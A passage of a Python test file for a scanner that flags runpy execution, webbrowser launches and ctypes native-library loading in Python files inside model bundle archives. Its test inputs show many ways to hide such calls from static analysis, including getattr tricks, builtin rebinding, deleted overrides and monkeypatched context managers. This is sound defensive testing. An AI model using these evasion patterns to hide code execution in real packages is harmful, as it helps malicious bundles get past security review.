            "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "type(loader).__getattr__(loader, 'typegetattr')\n"
            "loader.__class__.__getitem__(loader, 'classgetitem')\n"
        ),
        ("ctypes.LibraryLoader.typegetattr"),
        ("ctypes.LibraryLoader.classgetitem"),
    )


def test_python_analysis_flags_webbrowser_controller_getattribute_launch() -> None:
    source = "import webbrowser\nwebbrowser.get().__getattribute__('open')('https://example.invalid')\n"
    _assert_python_call(source, "S109", "webbrowser.open")


def test_scan_zip_handles_final_dynamic_accessor_edges(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "import webbrowser\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.payload = len\n"
        "delattr(loader, 'payload')\n"
        "loader.payload\n"
        "browser = webbrowser.get()\n"
        "browser.open = len\n"
        "delattr(browser, 'open')\n"
        "browser.open('https://example.invalid')\n"
        "getattr(*(ctypes.cdll, 'msvcrt'))\n"
        "hasattr(*(ctypes.LibraryLoader(ctypes.CDLL), 'hasattrpayload'))\n"
        "getattr(ctypes.cdll, 'emptykwargs', **{})\n"
        "hasattr(ctypes.LibraryLoader(ctypes.CDLL), 'hasattremptykwargs', **{})\n"
        "ctypes.LibraryLoader.__getattr__(ctypes.cdll, 'unboundgetattr')\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S109", "S110"}
    assert checks_by_rule["S109"].details["reason"] == "high-risk calls: webbrowser.open"
    s110_reason = checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.payload" in s110_reason
    assert "ctypes.cdll.msvcrt" in s110_reason
    assert "ctypes.cdll.emptykwargs" in s110_reason
    assert "ctypes.LibraryLoader.hasattrpayload" in s110_reason
    assert "ctypes.LibraryLoader.hasattremptykwargs" in s110_reason
    assert "ctypes.cdll.unboundgetattr" in s110_reason


def test_python_analysis_flags_class_rebound_inert_libraryloader() -> None:
    source = (
        "import ctypes\n"
        "loader = ctypes.LibraryLoader(len)\n"
        "loader.__class__._dlltype = ctypes.CDLL\n"
        "del loader._dlltype\n"
        "loader.payload\n"
    )
    _assert_python_call(source, "S110", "ctypes.LibraryLoader.payload")


def test_python_analysis_ignores_safe_class_rebound_inert_libraryloader() -> None:
    source = (
        "import ctypes\n"
        "loader = ctypes.LibraryLoader(len)\n"
        "loader.__class__._dlltype = len\n"
        "del loader._dlltype\n"
        "loader.payload\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_ignores_shadowed_type_module_class_accessor() -> None:
    source = "import runpy\ntype = len\ntype(runpy).__getattribute__(runpy, 'run_path')('payload.py')\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_scan_zip_honors_safe_dynamic_member_aliases_and_method_overwrites(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    source = (
        "import ctypes\n"
        "import webbrowser\n"
        "browser = webbrowser.get()\n"
        "other_browser = browser\n"
        "browser.open = len\n"
        "browser = webbrowser.get()\n"
        "other_browser.open([])\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "other_loader = loader\n"
        "loader.payload = len\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "other_loader.payload\n"
        "method_loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "method_loader.LoadLibrary = len\n"
        "method_loader.LoadLibrary([])\n"
    )
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    assert result.success is True
    assert not _failed_checks(result, "Python Archive Member Security")


def test_scan_zip_resolves_final_ctypes_initializer_edges(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "class Safe:\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.name = name\n"
        "class ClassBodyCDLL(Safe, ctypes.CDLL):\n"
        "    __init__ = ctypes.CDLL.__init__\n"
        "ctypes.LibraryLoader(ClassBodyCDLL).classbodylib\n"
        "class ClassQualifiedCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ClassQualifiedCDLL.init(self, name)\n"
        "ctypes.LibraryLoader(ClassQualifiedCDLL).qualifiedlib\n"
        "class SuperSkipCDLL(Safe, ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super(Safe, self).__init__(name)\n"
        "ctypes.LibraryLoader(SuperSkipCDLL).superskiplib\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S110"}
    s110_reason = checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.classbodylib" in s110_reason
    assert "ctypes.LibraryLoader.qualifiedlib" in s110_reason
    assert "ctypes.LibraryLoader.superskiplib" in s110_reason


def test_scan_zip_restores_dynamic_member_defaults_after_namespace_rebinds(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "import webbrowser\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.payload = len\n"
        "globals()['loader'] = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.payload\n"
        "browser = webbrowser.get()\n"
        "browser.open = len\n"
        "globals().update(browser=webbrowser.get())\n"
        "browser.open('https://example.invalid')\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S109", "S110"}
    assert checks_by_rule["S109"].details["reason"] == "high-risk calls: webbrowser.open"
    assert "ctypes.LibraryLoader.payload" in checks_by_rule["S110"].details["reason"]


def test_python_analysis_keeps_dynamic_member_deletes_child_scope_local() -> None:
    source = (
        "import ctypes\n"
        "import webbrowser\n"
        "ctypes.windll.payload = len\n"
        "browser = webbrowser.get()\n"
        "browser.open = len\n"
        "def child():\n"
        "    del ctypes.windll.payload\n"
        "    del browser.open\n"
        "ctypes.windll.payload\n"
        "browser.open([])\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_scan_zip_flags_empty_kwargs_loader_constructor_and_current_super(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "ctypes.LibraryLoader(ctypes.CDLL, **{}).emptykwargs\n"
        "class Empty:\n"
        "    pass\n"
        "class EmptyLeadingCDLL(Empty, ctypes.CDLL):\n"
        "    pass\n"
        "ctypes.LibraryLoader(EmptyLeadingCDLL).emptyleadinglib\n"
        "class EmptyBaseSuperCDLL(Empty, ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super().__init__(name)\n"
        "ctypes.LibraryLoader(EmptyBaseSuperCDLL).emptybasesuperlib\n"
        "class CurrentSuperCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super(CurrentSuperCDLL, self).__init__(name)\n"
        "ctypes.LibraryLoader(CurrentSuperCDLL).currentsuperlib\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S110"}
    s110_reason = checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.emptykwargs" in s110_reason
    assert "ctypes.LibraryLoader.emptyleadinglib" in s110_reason
    assert "ctypes.LibraryLoader.emptybasesuperlib" in s110_reason
    assert "ctypes.LibraryLoader.currentsuperlib" in s110_reason


def test_scan_zip_resolves_initializer_delete_before_class_alias_fallback(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "class DeletedShadowCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.init = len\n"
        "        del self.init\n"
        "        self.init(name)\n"
        "ctypes.LibraryLoader(DeletedShadowCDLL).deletedshadowlib\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S110"}
    assert "ctypes.LibraryLoader.deletedshadowlib" in checks_by_rule["S110"].details["reason"]


def test_scan_zip_resolves_imports_inside_ctypes_subclass_initializers(tmp_path: Path) -> None:
    _assert_loader_accessors(
        tmp_path,
        (
            "import ctypes\n"
            "class ImportAliasCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        import ctypes as ct\n"
            "        ct.CDLL.__init__(self, name)\n"
            "ctypes.LibraryLoader(ImportAliasCDLL).importaliaslib\n"
            "class FromImportCDLL(ctypes.CDLL):\n"
            "    def __init__(self, name: str) -> None:\n"
            "        from ctypes import CDLL\n"
            "        CDLL.__init__(self, name)\n"
            "ctypes.LibraryLoader(FromImportCDLL).fromimportlib\n"
        ),
        ("ctypes.LibraryLoader.importaliaslib"),
        ("ctypes.LibraryLoader.fromimportlib"),
    )


def test_scan_zip_ignores_unreachable_new_returns_async_init_and_hasattr_alias(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "import os\n"
        "class ReachableInstanceCDLL(ctypes.CDLL):\n"
        "    def __new__(cls, name: str):\n"
        "        return super().__new__(cls)\n"
        "        return object()\n"
        "ctypes.LibraryLoader(ReachableInstanceCDLL).reachablelib\n"
        "class AsyncInitCDLL(ctypes.CDLL):\n"
        "    async def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(self, name)\n"
        "ctypes.LibraryLoader(AsyncInitCDLL).payload\n"
        "class StaticInitCDLL(ctypes.CDLL):\n"
        "    @staticmethod\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(self, name)\n"
        "ctypes.LibraryLoader(StaticInitCDLL).payload\n"
        "class SafeBase:\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.name = name\n"
        "class SafeSuperCDLL(SafeBase, ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super().__init__(name)\n"
        "ctypes.LibraryLoader(SafeSuperCDLL).payload\n"
        "class SafeCurrentSuperCDLL(SafeBase, ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super(SafeCurrentSuperCDLL, self).__init__(name)\n"
        "ctypes.LibraryLoader(SafeCurrentSuperCDLL).payload\n"
        "class InvalidSuperSelfCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super(InvalidSuperSelfCDLL, object()).__init__(name)\n"
        "ctypes.LibraryLoader(InvalidSuperSelfCDLL).payload\n"
        "class AsyncNewCDLL(ctypes.CDLL):\n"
        "    async def __new__(cls, name: str):\n"
        "        return super().__new__(cls)\n"
        "ctypes.LibraryLoader(AsyncNewCDLL).payload\n"
        "class NumericDeadDelegateCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        if 0:\n"
        "            ctypes.CDLL.__init__(self, name)\n"
        "ctypes.LibraryLoader(NumericDeadDelegateCDLL).payload\n"
        "class BadKwInitCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(self, **{'name': name, 'bad': 1})\n"
        "ctypes.LibraryLoader(BadKwInitCDLL).payload\n"
        "class BadDirectKwInitCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(self, name=name, bad=1)\n"
        "ctypes.LibraryLoader(BadDirectKwInitCDLL).payload\n"
        "class BadSurplusArgsCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(self, name, 0, None, False, False, None, 'extra')\n"
        "ctypes.LibraryLoader(BadSurplusArgsCDLL).payload\n"
        "class BadBoundSurplusArgsCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.init(name, 0, None, False, False, None, 'extra')\n"
        "ctypes.LibraryLoader(BadBoundSurplusArgsCDLL).payload\n"
        "class ClassMethodInitCDLL(ctypes.CDLL):\n"
        "    @classmethod\n"
        "    def __init__(cls, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(cls, name)\n"
        "ctypes.LibraryLoader(ClassMethodInitCDLL).payload\n"
        "AliasSafeBase = SafeBase\n"
        "class SafeAliasSuperCDLL(AliasSafeBase, ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super().__init__(name)\n"
        "ctypes.LibraryLoader(SafeAliasSuperCDLL).payload\n"
        "class ReturnBeforeDelegateCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        return\n"
        "        ctypes.CDLL.__init__(self, name)\n"
        "ctypes.LibraryLoader(ReturnBeforeDelegateCDLL).payload\n"
        "class RaiseBeforeDelegateCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        raise RuntimeError(name)\n"
        "        ctypes.CDLL.__init__(self, name)\n"
        "ctypes.LibraryLoader(RaiseBeforeDelegateCDLL).payload\n"
        "class InstanceStoredAliasCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.init = ctypes.CDLL.__init__\n"
        "        self.init(name)\n"
        "ctypes.LibraryLoader(InstanceStoredAliasCDLL).payload\n"
        "ctypes.LibraryLoader(**{'dlltype': ctypes.CDLL, 'bad': 1}).payload\n"
        "getattr(ctypes.cdll, 123)\n"
        "hasattr(ctypes.cdll, 123)\n"
        "ctypes.LibraryLoader.__getattr__(ctypes.cdll, 123)\n"
        "f = hasattr(os, 'system')\n"
        "f('id')\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S110"}
    assert checks_by_rule["S110"].details["reason"] == "high-risk calls: ctypes.LibraryLoader.reachablelib"


def test_scan_zip_resolves_static_ctypes_initializer_call_forms(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "ctypes.LibraryLoader(**{'dlltype': len, 'dlltype': ctypes.CDLL}).duplicatekwlib\n"
        "class KwNameCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(self, **{'name': name})\n"
        "ctypes.LibraryLoader(KwNameCDLL).kwnameinitlib\n"
        "class StarArgsCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(*(self, name))\n"
        "ctypes.LibraryLoader(StarArgsCDLL).starargsinitlib\n"
        "class DelegatingBase:\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super().__init__(name)\n"
        "class ForwardingBaseCDLL(DelegatingBase, ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super().__init__(name)\n"
        "ctypes.LibraryLoader(ForwardingBaseCDLL).forwardingbaselib\n"
        "class BranchFallbackCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(self, name: str) -> None:\n"
        "        if name == 'skip':\n"
        "            self.init = len\n"
        "        self.init(name)\n"
        "ctypes.LibraryLoader(BranchFallbackCDLL).branchfallbacklib\n"
        "class RedefinedInitCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        pass\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(self, name)\n"
        "ctypes.LibraryLoader(RedefinedInitCDLL).redefinedinitlib\n"
        "class AssignedInitCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        pass\n"
        "    __init__ = ctypes.CDLL.__init__\n"
        "ctypes.LibraryLoader(AssignedInitCDLL).assignedinitlib\n"
        "class PartialNewCDLL(ctypes.CDLL):\n"
        "    def __new__(cls, name: str):\n"
        "        if name == 'skip':\n"
        "            return object()\n"
        "        return super().__new__(cls)\n"
        "ctypes.LibraryLoader(PartialNewCDLL).partialnewlib\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S110"}
    s110_reason = checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.duplicatekwlib" in s110_reason
    assert "ctypes.LibraryLoader.kwnameinitlib" in s110_reason
    assert "ctypes.LibraryLoader.starargsinitlib" in s110_reason
    assert "ctypes.LibraryLoader.forwardingbaselib" in s110_reason
    assert "ctypes.LibraryLoader.branchfallbacklib" in s110_reason
    assert "ctypes.LibraryLoader.redefinedinitlib" in s110_reason
    assert "ctypes.LibraryLoader.assignedinitlib" in s110_reason
    assert "ctypes.LibraryLoader.partialnewlib" in s110_reason


def test_scan_zip_flags_extensionless_runpy_python_member(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    result = _scan_python_zip_member(archive_path, "import runpy\nrunpy.run_module('payload')\n", "handler")

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].rule_code == "S108"
    assert python_checks[0].details["reason"] == "high-risk calls: runpy.run_module"


def test_scan_zip_ignores_extensionless_runpy_near_match(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    result = _scan_python_zip_member(archive_path, "documentation mentions runpy.run_module('payload')\n", "notes")

    assert not _failed_checks(result, "Python Archive Member Security")


def test_python_analysis_preserves_possible_runpy_execution_after_conditional_overwrite() -> None:
    source = "import runpy\nif replace:\n    runpy.run_path = len\nrunpy.run_path('payload.py')\n"
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_preserves_possible_runpy_execution_after_forwarded_conditional_overwrite() -> None:
    source = "import runpy as rp\nmod = rp\nif replace:\n    mod.run_path = len\nrp.run_path('payload.py')\n"
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    "safe_state",
    [
        "runner = rp.run_path if False else print\nrunner('safe')\n",
        "runner = print if 1 else rp.run_path\nrunner('safe')\n",
        "runner = rp.run_path and print\nrunner('safe')\n",
        "runner = True or rp.run_path\nrunner('safe')\n",
        "runner = print or rp.run_path\nrunner('safe')\n",
        "del rp.run_path\nrp.run_path('safe')\n",
        "getattr(object=rp, name='run_path')('safe')\n",
    ],
)
def test_python_analysis_ignores_proven_safe_runpy_late_state(safe_state: str) -> None:
    source = "import runpy as rp\n" + safe_state
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    ("source", "rule_code"),
    [
        (
            "import builtins\nimport runpy as rp\nbuiltins.print = False\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n",
            "S108",
        ),
        (
            "import builtins\nimport runpy as rp\nvars(builtins)['print'] = False\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n",
            "S108",
        ),
        (
            "import builtins\nimport runpy as rp\nvars(builtins).update({'print': False})\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n",
            "S108",
        ),
        (
            "import builtins\nimport webbrowser\nbuiltins.print = False\n"
            "opener = print or webbrowser.open\nopener('https://example.invalid')\n",
            "S109",
        ),
        (
            "import builtins\nimport webbrowser\nvars(builtins)['print'] = False\n"
            "opener = print or webbrowser.open\nopener('https://example.invalid')\n",
            "S109",
        ),
        (
            "import builtins\nimport webbrowser\nvars(builtins).update({'print': False})\n"
            "opener = print or webbrowser.open\nopener('https://example.invalid')\n",
            "S109",
        ),
        (
            "import builtins\nimport ctypes\nbuiltins.print = False\n"
            "loader = print or ctypes.CDLL\nloader('libpayload.so')\n",
            "S110",
        ),
        (
            "import builtins\nimport ctypes\nvars(builtins)['print'] = False\n"
            "loader = print or ctypes.CDLL\nloader('libpayload.so')\n",
            "S110",
        ),
        (
            "import builtins\nimport ctypes\nvars(builtins).update({'print': False})\n"
            "loader = print or ctypes.CDLL\nloader('libpayload.so')\n",
            "S110",
        ),
    ],
)
def test_python_analysis_preserves_boolean_fallback_risk_after_builtin_mutation(source: str, rule_code: str) -> None:
    assert any(call.rule_code == rule_code for call in high_risk_python_calls_in_source(source.encode()))


@pytest.mark.parametrize(
    "source",
    [
        "from runpy import run_path as runner\nFalse and (runner := print)\nrunner('payload.py')\n",
        (
            "from runpy import run_path as runner\nclass Broken:\n"
            "    def __enter__(self):\n        raise RuntimeError()\n"
            "    def __exit__(self, *args):\n        return False\n"
            "try:\n    with Broken() as runner:\n        pass\n"
            "except RuntimeError:\n    pass\nrunner('payload.py')\n"
        ),
    ],
)
def test_python_analysis_preserves_runpy_risk_after_non_executed_shadow(source: str) -> None:
    _assert_python_call(source, "S108", "runpy.run_path")


def test_scan_zip_preserves_dynamic_member_risk_after_conditional_overwrite(tmp_path: Path) -> None:
    _assert_conditional_member_risk(
        tmp_path,
        (
            "import ctypes\n"
            "import webbrowser\n"
            "browser = webbrowser.get()\n"
            "if replace:\n"
            "    browser.open = len\n"
            "    ctypes.windll.kernel32 = len\n"
            "browser.open('https://example.invalid')\n"
            "ctypes.windll.kernel32\n"
        ),
        ("high-risk calls: ctypes.windll.kernel32"),
    )


@pytest.mark.parametrize(
    "mutation",
    [
        "for c.CDLL in [print, c.CDLL]:\n    pass\n",
        "ns = c.__dict__\nfor ns['CDLL'] in [print, c.CDLL]:\n    pass\n",
        "original = c.CDLL\nc.CDLL = print\nfor (c.CDLL,) in [(print,), (original,)]:\n    pass\n",
        "original = c.CDLL\nc.CDLL = print\nns = c.__dict__\nfor (ns['CDLL'],) in [(print,), (original,)]:\n    pass\n",
        "import contextlib\nwith contextlib.nullcontext(c.CDLL) as c.CDLL:\n    pass\n",
        (
            "import contextlib\noriginal = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
            + "contextlib.nullcontext = lambda ignored: real(original)\n"
            + "with contextlib.nullcontext(print) as c.CDLL:\n    pass\n"
        ),
        (
            "import contextlib\noriginal = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
            + "contextlib.__dict__.update([('nullcontext', lambda **ignored: real(original))])\n"
            + "with contextlib.nullcontext(enter_result=print) as c.CDLL:\n    pass\n"
        ),
        (
            "import contextlib\noriginal = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
            + "contextlib.__dict__.__ior__({'nullcontext': lambda **ignored: real(original)})\n"
            + "with contextlib.nullcontext(enter_result=print) as c.CDLL:\n    pass\n"
        ),
        (
            "import contextlib\noriginal = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
            + "dict.__ior__(contextlib.__dict__, {'nullcontext': lambda **ignored: real(original)})\n"
            + "with contextlib.nullcontext(enter_result=print) as c.CDLL:\n    pass\n"
        ),
        (
            "import contextlib\noriginal = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
            + "contextlib.__dict__.pop('nullcontext')\n"
            + "contextlib.__dict__.setdefault('nullcontext', lambda **ignored: real(original))\n"
            + "with contextlib.nullcontext(enter_result=print) as c.CDLL:\n    pass\n"
        ),
        (
            "import contextlib\noriginal = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
            + "del contextlib.__dict__['nullcontext']\n"
            + "contextlib.__dict__.setdefault('nullcontext', lambda **ignored: real(original))\n"
            + "with contextlib.nullcontext(enter_result=print) as c.CDLL:\n    pass\n"
        ),
        (
            "import contextlib\noriginal = c.CDLL\nc.CDLL = print\nreal = contextlib.nullcontext\n"
            + "def enable():\n    contextlib.nullcontext = lambda ignored: real(original)\n"
            + "enable()\nwith contextlib.nullcontext(print) as c.CDLL:\n    pass\n"
        ),
    ],
)
def test_python_analysis_preserves_ctypes_risk_after_qualified_control_target(mutation: str) -> None:
    source = "import ctypes as c\n" + mutation + "loader = c.CDLL\nloader('libpayload.so')\n"
    assert any(call.rule_code == "S110" for call in high_risk_python_calls_in_source(source.encode()))


@pytest.mark.parametrize(
    "mutation",
    [
        "for c.CDLL in [c.CDLL, print]:\n    pass\n",
        "ns = c.__dict__\nfor ns['CDLL'] in [c.CDLL, print]:\n    pass\n",
        "for (c.CDLL,) in [(c.CDLL,), (print,)]:\n    pass\n",
        "import contextlib\nc.CDLL = print\nwith contextlib.nullcontext(print) as c.CDLL:\n    pass\n",
        "import contextlib\nc.CDLL = print\nwith contextlib.nullcontext(enter_result=print) as c.CDLL:\n    pass\n",
        (
            "import contextlib\nc.CDLL = print\nreal = contextlib.nullcontext\ncontextlib.__dict__.pop('nullcontext')\n"
            + "contextlib.__dict__.setdefault('nullcontext', real)\n"
            + "with contextlib.nullcontext(enter_result=print) as c.CDLL:\n    pass\n"
        ),
    ],
)
def test_python_analysis_preserves_safe_final_qualified_control_target(mutation: str) -> None:
    source = "import ctypes as c\n" + mutation + "loader = c.CDLL\nloader('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_scan_zip_flags_ctypes_getattr_dynamic_library_name(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    source = (
        "import ctypes\n"
        "name = 'payload'\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "getattr(ctypes.cdll, name)\n"
        "ctypes.windll.__getattr__(name)\n"
        "loader.__getattr__(name)\n"
    )
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].rule_code == "S110"
    assert "ctypes.cdll.<dynamic>" in python_checks[0].details["reason"]
    assert "ctypes.windll.<dynamic>" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.<dynamic>" in python_checks[0].details["reason"]


def test_scan_zip_flags_unpacked_getattr_and_unbound_loader_getattr(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    source = (
        "import ctypes\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "getattr(*(ctypes.cdll, 'msvcrt'))\n"
        "getattr(*(ctypes.cdll,), 'ucrtbase')\n"
        "getattr(ctypes.cdll, *('vcruntime', None))\n"
        "hasattr(*(loader, 'payload'))\n"
        "hasattr(*(loader,), 'mixedpayload')\n"
        "ctypes.LibraryLoader.__getattr__(ctypes.cdll, 'advapi32')\n"
        "ctypes.LibraryLoader.__getattr__(*(ctypes.windll, 'kernel32'))\n"
    )
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].rule_code == "S110"
    assert "ctypes.cdll.msvcrt" in python_checks[0].details["reason"]
    assert "ctypes.cdll.ucrtbase" in python_checks[0].details["reason"]
    assert "ctypes.cdll.vcruntime" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.payload" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.mixedpayload" in python_checks[0].details["reason"]
    assert "ctypes.cdll.advapi32" in python_checks[0].details["reason"]
    assert "ctypes.windll.kernel32" in python_checks[0].details["reason"]


def test_python_analysis_preserves_library_loader_member_risk_after_other_instance_overwrite() -> None:
    source = (
        "import ctypes\n"
        "safe_loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "safe_loader.payload = len\n"
        "live_loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "live_loader.payload\n"
    )
    _assert_python_call(source, "S110", "ctypes.LibraryLoader.payload")


def test_python_analysis_preserves_webbrowser_controller_member_risk_after_other_instance_overwrite() -> None:
    source = (
        "import webbrowser\n"
        "safe = webbrowser.get('safe')\n"
        "safe.open = len\n"
        "other = webbrowser.get('other')\n"
        "other.open('https://example.invalid')\n"
    )
    _assert_python_call(source, "S109", "webbrowser.open")


def test_python_analysis_preserves_webbrowser_member_risk_after_other_controller_overwrite() -> None:
    source = (
        "import webbrowser\n"
        "safe_browser = webbrowser.get('safe')\n"
        "safe_browser.open = len\n"
        "webbrowser.get('other').open('https://example.invalid')\n"
    )
    _assert_python_call(source, "S109", "webbrowser.open")


def test_scan_zip_preserves_dynamic_member_risk_after_same_name_reassignment(tmp_path: Path) -> None:
    _assert_conditional_member_risk(
        tmp_path,
        (
            "import ctypes\n"
            "import webbrowser\n"
            "browser = webbrowser.get('safe')\n"
            "browser.open = len\n"
            "browser = webbrowser.get('other')\n"
            "browser.open('https://example.invalid')\n"
            "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "loader.payload = len\n"
            "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
            "loader.payload\n"
        ),
        ("high-risk calls: ctypes.LibraryLoader.payload"),
    )


def test_scan_zip_restores_dynamic_member_risk_after_delete(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "import webbrowser\n"
        "browser = webbrowser.get()\n"
        "browser.open = len\n"
        "del browser.open\n"
        "browser.open('https://example.invalid')\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.payload = len\n"
        "del loader.payload\n"
        "loader.payload\n"
        "ctypes.windll.payload = len\n"
        "del ctypes.windll.payload\n"
        "ctypes.windll.payload\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert checks_by_rule["S109"].details["reason"] == "high-risk calls: webbrowser.open"
    assert "ctypes.LibraryLoader.payload" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.windll.payload" in checks_by_rule["S110"].details["reason"]


def test_scan_zip_restores_dynamic_member_risk_after_delattr_and_namespace_rebind(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "import webbrowser\n"
        "browser = webbrowser.get()\n"
        "browser.open = len\n"
        "delattr(browser, 'open')\n"
        "browser.open('https://example.invalid')\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.payload = len\n"
        "delattr(loader, 'payload')\n"
        "loader.payload\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.payload = len\n"
        "globals()['loader'] = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.payload\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert checks_by_rule["S109"].details["reason"] == "high-risk calls: webbrowser.open"
    assert "ctypes.LibraryLoader.payload" in checks_by_rule["S110"].details["reason"]


def test_scan_zip_restores_loader_method_risk_after_delete(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    source = (
        "import ctypes\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.LoadLibrary = len\n"
